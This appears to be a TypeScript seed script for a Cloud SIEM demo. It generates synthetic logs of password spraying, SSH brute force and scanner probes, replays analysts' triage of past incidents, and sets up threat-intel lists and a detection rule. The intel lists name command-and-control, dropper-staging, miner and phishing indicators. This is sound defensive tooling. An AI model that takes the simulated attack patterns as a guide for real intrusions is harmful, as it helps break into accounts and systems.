  const kath = consoleSession(book, { t: t4 - 5 * MIN, person: KATHERINE, role: 'AcmeEngineer', reads: 2 });
  trail(book, {
    t: t4 - MIN,
    who: kath,
    source: 'ec2',
    name: 'AuthorizeSecurityGroupIngress',
    ip: OFFICE,
    ua: CONSOLE_UA,
    email: KATHERINE.login,
    req: {
      groupId: 'sg-0c4d5e6f708192a3b',
      ipPermissions: {
        items: [
          {
            ipProtocol: 'tcp',
            fromPort: 443,
            toPort: 443,
            groups: {},
            ipRanges: { items: [{ cidrIp: '0.0.0.0/0', description: 'storefront' }] },
            ipv6Ranges: { items: [{ cidrIpv6: '::/0', description: 'storefront' }] },
            prefixListIds: {},
          },
        ],
      },
    },
    resp: { requestId: uuid(), _return: true },
  });

  // H5: Helm reading its release history during a rollback.
  const t5 = now - H5_AGO;
  for (let i = 0; i < 32; i++) {
    const pod = PODS[i % PODS.length];
    k8s(book, {
      t: t5 - 4 * MIN + i * 7.5 * SEC,
      user: 'ci-deployer',
      groups: CI_GROUPS,
      ip: CI_RUNNER,
      ua: HELM,
      verb: 'get',
      resource: 'secrets',
      namespace: pod.ns,
      name: `sh.helm.release.v1.${pod.app}.v${60 - Math.floor(i / PODS.length)}`,
    });
  }

  // H6: the month-end report with reporting-legacy.
  const t6 = now - H6_AGO;
  legacyReport(book, t6 - 2 * MIN);

  // H7: password spraying from a VPS, no successes.
  const t7 = now - H7_AGO;
  const targets = [...OFFICE_STAFF, ADA, GRACE, ALAN];
  targets.forEach((who, i) => {
    okta(book, {
      t: t7 - 4 * MIN + (i * 3 * MIN) / targets.length,
      who,
      ip: H7_SPRAYER,
      ua: UA.python,
      type: 'user.session.start',
      display: 'User login to Okta',
      result: 'FAILURE',
      reason: 'INVALID_CREDENTIALS',
    });
  });

  const archive = (archiveReason: SignalPatch['archiveReason'], comment?: string): SignalPatch => ({ status: 'archived', archiveReason, ...(comment ? { comment } : {}) });
  return [
    {
      rule: 'web-scanner-user-agent',
      t: t1,
      steps: [
        {
          at: 22 * MIN,
          who: 'grace',
          patch: archive('testing', 'Authorised pentest by Redline Security (SEC-412). Asked Ada to suppress their scanner IP for the rest of the engagement.'),
        },
      ],
    },
    { rule: 'web-path-traversal', t: t1, steps: [{ at: 24 * MIN, who: 'grace', patch: archive('duplicate', 'Same Redline Security pentest (SEC-412).') }] },
    {
      rule: 'okta-mfa-push-fatigue',
      t: t2,
      steps: [
        {
          at: 35 * MIN,
          who: 'ada',
          assign: true,
          patch: {
            comment: 'Called Grace: she swapped phones this morning and Okta Verify was still on the old one, so she denied prompts she did not expect. Re-enrolled her and removed the old device.',
          },
        },
        { at: 50 * MIN, who: 'ada', patch: archive('true_positive_benign') },
      ],
    },
    {
      rule: 'linux-ssh-brute-force',
      t: t3,
      steps: [{ at: 40 * MIN, who: 'ada', patch: archive('resolved', 'Blocked 198.51.100.27 at the NACL; password logins still allowed for ubuntu on bastion-1: OPS-311.') }],
    },
    {
      rule: 'aws-security-group-open-to-world',
      t: t4,
      steps: [{ at: 15 * MIN, who: 'grace', patch: archive('true_positive_benign', 'CHG-2291: Katherine opened 443 on the storefront load balancer, which is public by design.') }],
    },
    {
      rule: 'k8s-secrets-enumeration',
      t: t5,
      steps: [{ at: 30 * MIN, who: 'alan', patch: archive('false_positive', 'Helm reading its release history during the checkout rollback; expected for ci-deployer.') }],
    },
    {
      rule: 'aws-console-login-without-mfa',
      t: t6,
      steps: [
        {
          at: 20 * MIN,
          who: 'katherine',
          patch: { status: 'under_review', comment: 'Dorothy runs the finance month-end report with this user. Checking why it still has console access.' },
        },
        { at: 3 * HOUR, who: 'katherine', patch: archive('true_positive_benign', 'FIN-88 moves the report to SSO and removes the console password.') },
      ],
    },
    {
      rule: 'okta-password-spraying',
      t: t7,
      steps: [{ at: 25 * MIN, who: 'ada', patch: archive('resolved', 'No successful sign-ins from 198.51.100.171; blocked it with an Okta network zone.') }],
    },
  ];
}

// ------------------------------------------------------------------------------------- replaying history

async function ruleIds(ctx: Ctx): Promise<Map<string, string>> {
  await ensureBuiltinRules(ctx);
  const rows = await ctx.db.select({ id: siemRules.id, key: siemRules.key }).from(siemRules);
  return new Map(rows.flatMap((r) => (r.key ? [[r.key, r.id] as [string, string]] : [])));
}

async function latestSignal(ctx: Ctx, ruleId: string, from: number, to: number): Promise<{ id: string; status: string } | undefined> {
  const [row] = await ctx.db
    .select({ id: siemSignals.id, status: siemSignals.status })
    .from(siemSignals)
    .where(and(eq(siemSignals.ruleId, ruleId), gte(siemSignals.lastSeen, new Date(from)), lte(siemSignals.lastSeen, new Date(to))))
    .orderBy(desc(siemSignals.lastSeen))
    .limit(1);
  return row;
}

async function lastEventId(ctx: Ctx): Promise<number> {
  const [row] = await ctx.db.select({ max: sql<number>`coalesce(max(${siemSignalEvents.id}), 0)` }).from(siemSignalEvents);
  return Number(row?.max ?? 0);
}

/** Dates a signal's newest events (those after `afterId`) as if they happened at `at`. */
async function stamp(ctx: Ctx, signalId: string, at: number, afterId: number, created = false): Promise<void> {
  const when = new Date(at);
  await ctx.db
    .update(siemSignalEvents)
    .set({ createdAt: when })
    .where(and(eq(siemSignalEvents.signalId, signalId), gt(siemSignalEvents.id, afterId)));
  await ctx.db
    .update(siemSignals)
    .set(created ? { createdAt: when, updatedAt: when } : { updatedAt: when })
    .where(eq(siemSignals.id, signalId));
}

/** Runs the rule over the incident as the engine did at the time, then replays the team's triage. */
async function replay(kit: SiemSeedKit, ruleId: string, inc: Incident): Promise<void> {
  const { ctx } = kit;
  try {
    await runRuleNow(ctx, ruleId, { since: inc.t - 25 * MIN, now: inc.t + 2 * MIN });
    const sig = await latestSignal(ctx, ruleId, inc.t - 30 * MIN, inc.t + 5 * MIN);
    if (!sig) {
      kit.log(`Cloud SIEM demo: ${inc.rule} raised nothing for its incident`);
      return;
    }
    await stamp(ctx, sig.id, inc.t + MIN, 0, true);
    for (const step of inc.steps) {
      const after = await lastEventId(ctx);
      const patch = step.assign ? { ...step.patch, assigneeId: kit.people[step.who].id } : step.patch;
      await updateSignal(ctx, sig.id, patch, kit.people[step.who].id);
      await stamp(ctx, sig.id, inc.t + step.at, after);
    }
  } catch (err) {
    kit.log(`Cloud SIEM demo: replaying ${inc.rule} failed: ${errorMessage(err)}`);
  }
}

// ------------------------------------------------------------------------------------- setup through the API

async function configure(kit: SiemSeedKit, ids: Map<string, string>, now: number): Promise<void> {
  const { api, people, opsChannelId } = kit;

  const feed = await api('POST', '/security/intel/lists', {
    name: FEED,
    description: 'Indicators from the Acme security team, our MSSP and recent incidents.',
    severity: 'high',
  });
  await api('POST', `/security/intel/lists/${feed.id}/indicators`, {
    indicators: [
      { value: ATTACKER, threat: 'Credential stuffing and MFA fatigue', confidence: 90, description: 'Seen against several Okta tenants this week (MSSP advisory 2026-118).' },
      { value: C2, threat: 'Command and control', confidence: 95, description: 'Reverse shells and XMRig stratum proxy.' },
      { value: 'badcdn.example', threat: 'Malware staging', confidence: 85, description: 'Serves Linux droppers (x.sh) and XMRig builds.' },
      { value: SSH_BOT, threat: 'SSH brute-force botnet', confidence: 80 },
      { value: '198.51.100.128/27', threat: 'Bulletproof hosting', confidence: 60 },
      { value: 'evil-updates.example', threat: 'Fake software updates', confidence: 70 },
      { value: 'acme-sso-login.example', threat: 'Phishing kit impersonating Acme SSO', confidence: 90, description: 'Registered last month; reported by two employees.' },
      { value: '2001:db8:dead::/48', threat: 'Bulletproof hosting', confidence: 50 },
    ],
  });
  const tor = await api('POST', '/security/intel/lists', { name: 'Tor exit nodes', description: 'Refreshed daily from the Tor bulk exit list.', severity: 'medium' });
  await api('POST', `/security/intel/lists/${tor.id}/indicators`, {
    indicators: [WEB_ATTACKER, '198.51.100.241', '198.51.100.242', '198.51.100.243', '2001:db8:7a11::/48'].map((value) => ({ value, threat: 'Tor exit node' })),
  });

  const policies = await api<Json[]>('GET', '/escalation-policies');
  const policy =
    policies.find((p) => p.name === 'Security on-call') ??
    (await api<Json>('POST', '/escalation-policies', {
      name: 'Security on-call',
      description: 'Critical Cloud SIEM signals: Grace leads security on-call, Ada backs her up.',
      repeat: 1,
      steps: [
        { delayMinutes: 10, targets: [{ type: 'user', id: people.grace.id }, ...(opsChannelId ? [{ type: 'channel', id: opsChannelId }] : [])] },
        { delayMinutes: 15, targets: [{ type: 'user', id: people.ada.id }] },
      ],
    }));
  const services = await api<Json[]>('GET', '/services');
  const service =
    services.find((s) => s.name === 'Security') ??
    (await api<Json>('POST', '/services', { name: 'Security', description: 'Cloud SIEM signals: account takeovers, intrusions and data theft.', escalationPolicyId: policy.id }));
  await api('PUT', '/security/settings', {
    serviceId: service.id,
    pageMinSeverity: 'critical',
    notifyMinSeverity: 'high',
    channelIds: opsChannelId ? [opsChannelId] : [],
  });

  await api('POST', '/security/suppressions', {
    name: 'Quarterly pentest (Redline Security)',
    ruleId: ids.get('web-scanner-user-agent') ?? null,
    query: `@network.client.ip:${PENTEST}`,
    reason: 'SEC-412: authorised external pentest by Redline Security; their scanner runs from this address until the engagement ends.',
    expiresAt: now + 10 * DAY,
  });

  await api('POST', '/security/rules', {
    name: 'Storefront admin requests from outside the office',
    severity: 'medium',
    tactic: 'TA0001',
    technique: 'T1190',
    definition: {
      type: 'threshold',
      query: `source:nginx @http.url:/admin* -@network.client.ip:${OFFICE}`,
      groupBy: ['@network.client.ip'],
      measure: 'count',
      operator: '>=',
      threshold: 1,
      windowMinutes: 10,
    },
    description: 'The storefront admin only answers the office network. Requests from anywhere else are probes, or the allow list is broken.',
    triage: `1. Check the status codes: a 200 means the allow list let the request through.
2. Look at what else the address requested and block it at the edge.`,
    tags: ['team:storefront', 'custom'],
  });
}

async function banner(ctx: Ctx): Promise<string> {
  const [row] = await ctx.db.select({ n: sql<number>`count(*)::int` }).from(siemRules).where(eq(siemRules.enabled, true));
  return `Cloud SIEM:   ${Number(row?.n ?? 0)} detection rules over Okta, AWS, Linux, web and Kubernetes logs; an account takeover is in progress (/security)`;
}

async function seedAll(kit: SiemSeedKit): Promise<SiemSeedResult> {
  const { ctx, api } = kit;
  rand = mulberry32(20261214);
  visitors = Array.from({ length: 400 }, () => `198.18.${int(0, 255)}.${int(1, 254)}`);
  const ids = await ruleIds(ctx);
  const { lists } = await api<{ lists: Json[] }>('GET', '/security/intel/lists');
  if (lists.some((l) => l.name === FEED)) return { pillar: livePillar(kit, [await banner(ctx)], false), logs: 0 };

  const now = Date.now();
  const book = new Book();
  baseline(book, now);
  attack(book, now);
  const incidents = historic(book, now);
  book.logs.sort((a, b) => a.timestamp - b.timestamp);
  let written = 0;
  for (let i = 0; i < book.logs.length; i += LOG_SLICE) {
    const res = await writeLogs(ctx, book.logs.slice(i, i + LOG_SLICE));
    written += res.accepted;
    if (res.rejected) kit.log(`Cloud SIEM demo: ${res.rejected} logs rejected (${res.errors?.[0] ?? 'no reason given'})`);
  }

  // Replays run before paging is configured and before the pentest suppression exists, like the real week.
  const used = new Set<string>();
  for (const inc of incidents) {
    const id = ids.get(inc.rule);
    if (!id) continue;
    used.add(id);
    await replay(kit, id, inc);
  }
  if (used.size) {
    await ctx.db
      .update(siemRules)
      .set({ cursorAt: null })
      .where(inArray(siemRules.id, [...used]));
    for (const id of used) await clearRuleState(ctx, id);
  }

  await configure(kit, ids, now);
  await forwardAuditLog(ctx, { force: true });
  return { pillar: livePillar(kit, [await banner(ctx)], true), logs: written };
}

// ------------------------------------------------------------------------------------- live

const NUCLEI_PATHS = PENTEST_PATHS.slice(0, 25);

/** Twenty seconds of normal activity, plus an SSH brute force or a scanner every hour. */
function liveTick(book: Book, now: number, tick: number): void {
  const t = () => now - int(1, 19) * SEC;
  for (let i = int(1, 2); i > 0; i--) visit(book, t());
  if (chance(0.5)) miss(book, t());
  if (chance(0.15)) {
    oktaSignIn(book, pick(STAFF.filter((s) => s !== KATHERINE)), now - 16 * SEC, { apps: [pick(SSO_APPS)], offsets: [2 * SEC, 8 * SEC, 14 * SEC] });
  }
  if (chance(0.5)) k8sRead(book, t(), pick([ALAN, GRACE]));
  for (let i = int(1, 2); i > 0; i--) {
    const h = pick(HOSTS);
    dns(book, t(), h, pick(DNS_NAMES[h.role]));
  }
  if (chance(0.3)) {
    const who = assumedRole('github-actions-deploy', 'GitHubActions', now - 10 * MIN, false);
    trail(book, { t: t(), who, source: 'ecr', name: 'DescribeImages', ip: `198.19.40.${int(2, 250)}`, ua: runnerCli('ecr.describe-images'), req: { repositoryName: 'acme-shop' } });
  }
  if (chance(0.05)) sshd(book, { t: t(), host: BASTION, ip: CI_RUNNER, user: 'deploy', ok: true, method: 'publickey' });
  if (tick % 120 === 20) {
    const ip = LIVE_NOISE[Math.floor(tick / 120) % LIVE_NOISE.length];
    for (let i = 0; i < 24; i++) sshd(book, { t: now - 19 * SEC + i * 750, host: BASTION, ip, user: pick(BOT_USERS), ok: false });
  }
  if (tick % 120 === 80) {
    const ip = pick(NOISE);
    NUCLEI_PATHS.forEach((url, i) => nginx(book, { t: now - 19 * SEC + i * 700, host: pick(WEBS), ip, url, status: 404, ua: NUCLEI }));
  }
}

/** The team starts on the live signals. */
async function triage(kit: SiemSeedKit): Promise<void> {
  const { ctx, people } = kit;
  const ids = await ruleIds(ctx);
  const plan: Array<[string, PersonKey, SignalPatch]> = [
    [
      'okta-brute-force-success',
      'grace',
      {
        status: 'under_review',
        assigneeId: people.grace.id,
        comment:
          'Katherine is at her desk in Chicago and did not sign in from Romania; she approved a push by mistake. Cleared her Okta sessions, reset her password and factors, revoked her AWS sessions. Now checking what the attacker did as AcmeAdmin.',
      },
    ],
    [
      'k8s-exec-into-pod',
      'alan',
      { status: 'archived', archiveReason: 'true_positive_benign', comment: 'That was me: a read-only look at the Stripe webhook backlog in payments-api.' },
    ],
    ['opsvorn-admin-created', 'ada', { status: 'archived', archiveReason: 'true_positive_benign', comment: 'I made Grace an admin: she leads security on-call.' }],
    ['opsvorn-api-key-burst', 'ada', { status: 'archived', archiveReason: 'testing', comment: 'Demo setup.' }],
    ['opsvorn-mass-deletion', 'ada', { status: 'archived', archiveReason: 'testing', comment: 'Demo setup.' }],
  ];
  for (const [rule, who, patch] of plan) {
    const id = ids.get(rule);
    if (!id) continue;
    try {
      await runRuleNow(ctx, id);
      const now = Date.now();
      const sig = await latestSignal(ctx, id, now - 2 * HOUR, now);
      if (sig?.status === 'open') await updateSignal(ctx, sig.id, patch, people[who].id);
    } catch (err) {
      kit.log(`Cloud SIEM demo: triaging ${rule} failed: ${errorMessage(err)}`);
    }
  }
}

function livePillar(kit: SiemSeedKit, lines: string[], withTriage: boolean): DemoPillar {
  let feed: ReturnType<typeof setInterval> | undefined;
  let triageTimer: ReturnType<typeof setTimeout> | undefined;
  let tick = 0;
  let busy = false;
  let inflight: Promise<void> | null = null;
  let triaging: Promise<void> | null = null;
  const run = () => {
    if (busy) return;
    busy = true;
    const book = new Book();
    liveTick(book, Date.now(), tick++);
    inflight = writeLogs(kit.ctx, book.logs)
      .then(
        () => undefined,
        (err: unknown) => kit.log(`Cloud SIEM demo feed: ${errorMessage(err)}`),
      )
      .finally(() => {
        busy = false;
        inflight = null;
      });
  };
  return {
    lines,
    start() {
      run();
      feed = setInterval(run, 30 * SEC);
      feed.unref();
      if (withTriage) {
        triageTimer = setTimeout(() => {
          triaging = triage(kit).finally(() => {
            triaging = null;
          });
        }, 45 * SEC);
        triageTimer.unref();
      }
    },
    async stop() {
      if (feed) clearInterval(feed);
      if (triageTimer) clearTimeout(triageTimer);
      feed = triageTimer = undefined;
      await Promise.all([inflight, triaging]);
    },
  };
}
